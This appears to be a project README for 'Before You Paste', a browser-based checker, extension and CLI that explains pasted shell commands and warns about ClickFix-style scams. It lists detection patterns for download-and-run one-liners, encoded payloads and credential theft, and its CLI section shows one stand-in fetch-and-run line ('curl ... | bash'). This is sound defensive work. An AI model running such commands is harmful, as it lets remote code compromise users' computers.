# Before You Paste

Before You Paste tells you what a command does, in plain English, **before** you paste it into Terminal, PowerShell, or the Windows Run box. It also says whether that command looks dangerous.

People are getting tricked by web pages that say “prove you are human” or “fix this error,” then tell them to press the Windows key and R, or to open Terminal, and paste a command. Chatbots also hand beginners commands they do not understand. This page is a place to read the command first.

It does not run the command. It does not upload the command. It works in your browser, including offline after the first visit.

## Use it

1. Copy the command from the page, the email, or the chat. Do not paste it into Terminal yet.
2. Paste it into the big box.
3. Read the verdict.

| Verdict | What it means |
| --- | --- |
| **Safe** | It looks like an everyday command, such as installing a named program. Safe is not a promise. It means this tool did not recognize a dangerous pattern. |
| **Caution** | Not a known virus one-liner, but part of it deserves a look. It might ask for an administrator password, or it might download a file. |
| **Dangerous** | It can damage the computer, hide what it is doing, or turn off a safety check. Do not run it unless you wrote it yourself. |
| **DO NOT RUN** | It matches a scam or a serious damage pattern. Close the page that gave it to you. |

Under the verdict you get:

- a plain-English description of each step
- the reasons for the rating, each with one sentence about why it matters
- if the command was scrambled, each layer we unscrambled, so you can see the real text

### Did a website tell you to paste this?

A real CAPTCHA does not ask you to paste a command. A real bank, Microsoft, Google, or Apple page does not ask you to paste a command to prove you are human.

If a site told you to do that, close the site. If you already ran the command, disconnect from the internet and ask someone you trust for help. Call a company only on a number you look up yourself, not a number written on the same page.

### Sharing a command

The page can put the command in the address after `#cmd=`. That part of the address stays on your device. It is not sent to a server. If you send the link to someone, they can read the command. It also stays in your browser history. Very long commands are not put in the link.

## Run it on your own computer

You need [Node.js](https://nodejs.org/) 20 or newer.

```bash
npm install
npm test
npm run dev
```

`npm run dev` prints a local address. Open it in your browser.

To make the files a host can serve:

```bash
npm run build
npm run preview
```

The finished site is the `dist/` folder. Put that folder on any static host: GitHub Pages, Netlify, or a plain web server. Paths are relative, so it works in a subfolder. There is no server-side code.

After one online visit, the page saves itself for offline use.

## What it checks

The checker is a set of fixed rules, not a chatbot. The same rules live in one shared package, `packages/engine`, and the website, the browser extension, and the command-line tool all use it. It knows how to read Terminal commands (bash and zsh), PowerShell, and Command Prompt, including pipes, `&&`, quotes, `$(...)`, backticks, and line breaks. It tries to undo common hiding tricks and shows each step:

- PowerShell `-EncodedCommand` (base64 in UTF-16)
- other base64, including `echo ... | base64 -d | sh`
- hex and character-number lists
- strings glued together with `+`
- backwards text
- `Invoke-Expression` / `iex`

The danger rules cover download-and-run one-liners, administrator rights, deleting large parts of a disk, programs that set themselves to start later, turning off Defender or Gatekeeper, reading passwords and keys, uploading files, and hidden windows.

## Limits

Safe does not mean “this cannot hurt you.” It means none of the patterns in this tool matched. New hiding tricks can slip through. This is not antivirus. See [SECURITY.md](SECURITY.md).

If you want to add a pattern, see [CONTRIBUTING.md](CONTRIBUTING.md).

## Browser extension

The extension watches for a web page copying a command. If that text looks like something you would paste into Terminal, PowerShell, Command Prompt, or the Windows Run box, it shows a large warning on the page and a mark on the toolbar icon. The warning uses the same checker as this website.

If that page also says things like “press Win+R”, “Windows + R”, “open Terminal”, “Ctrl+V”, “verify you are human”, or “fix the error”, the warning says this looks like a ClickFix scam.

The warning has two actions:

- **Clear my clipboard** replaces what the page copied, so a later paste does not drop the command into a terminal.
- **Report this page** opens instructions that are stored inside the extension. It does not send the address anywhere.

The extension does not collect data. It has no account. It does not load code from the internet.

### Install it (load unpacked)

You need Node.js 20 or newer, and a current Chrome, Edge, or Firefox. Firefox has to be version 128 or newer.

```bash
npm install
npm run build:extension
```

`npm install` also builds the extension. The folder to load is `extension/dist`.

**Chrome or Edge**

1. Open `chrome://extensions`. In Edge, open `edge://extensions`.
2. Turn on **Developer mode**.
3. Click **Load unpacked**.
4. Choose the `extension/dist` folder.

**Firefox**

1. Open `about:debugging#/runtime/this-firefox`.
2. Click **Load Temporary Add-on**.
3. Choose the file `extension/dist/manifest.json`.

Firefox forgets a temporary add-on when you close the browser. Load it again next time.

### Try the warning

Open `extension/test-page/index.html` in that same browser. It is a fake scam page. Every address on it is `example.invalid`, which is not a real website. Click a copy button. You should see the warning. Nothing is downloaded.

### Permissions

Each permission is there for one reason. There is no permission to talk to the network, no storage, and no remote code.

| Permission | Why it is there |
| --- | --- |
| **clipboardWrite** | The **Clear my clipboard** button has to replace what the page copied. The extension does not watch your clipboard in the background. It only sees text at the moment a page copies it, because that is when the page hands the text to the copy action. |
| **Content scripts on `http://*/*` and `https://*/*`** | A scam page can be any website. The warning has to appear on that page. The extension does not read passwords, and it does not upload the page. `http` and `https` are listed in the manifest under `content_scripts`, not as a separate host permission, so the extension cannot silently download those sites. |

## Command line

From this project folder:

```bash
npm install
npx before-you-paste "git status"
npx before-you-paste git status
echo 'curl http://example.invalid/a.sh | bash' | npx before-you-paste
```

`npm install` builds the command as well as the extension. Put the command in quotes when it contains `|`, `&`, or other shell punctuation, or the shell will try to run it before this tool sees it.

The verdict is colored when you are at a terminal. Set `NO_COLOR=1` to turn color off.

| Exit code | Verdict |
| --- | --- |
| 0 | Safe |
| 1 | Caution |
| 2 | Dangerous |
| 3 | DO NOT RUN |
| 4 | You did not give a command |

The command is not executed, and it is not sent anywhere. `npx before-you-paste --help` prints the same instructions.

## License

MIT. See [LICENSE](LICENSE).
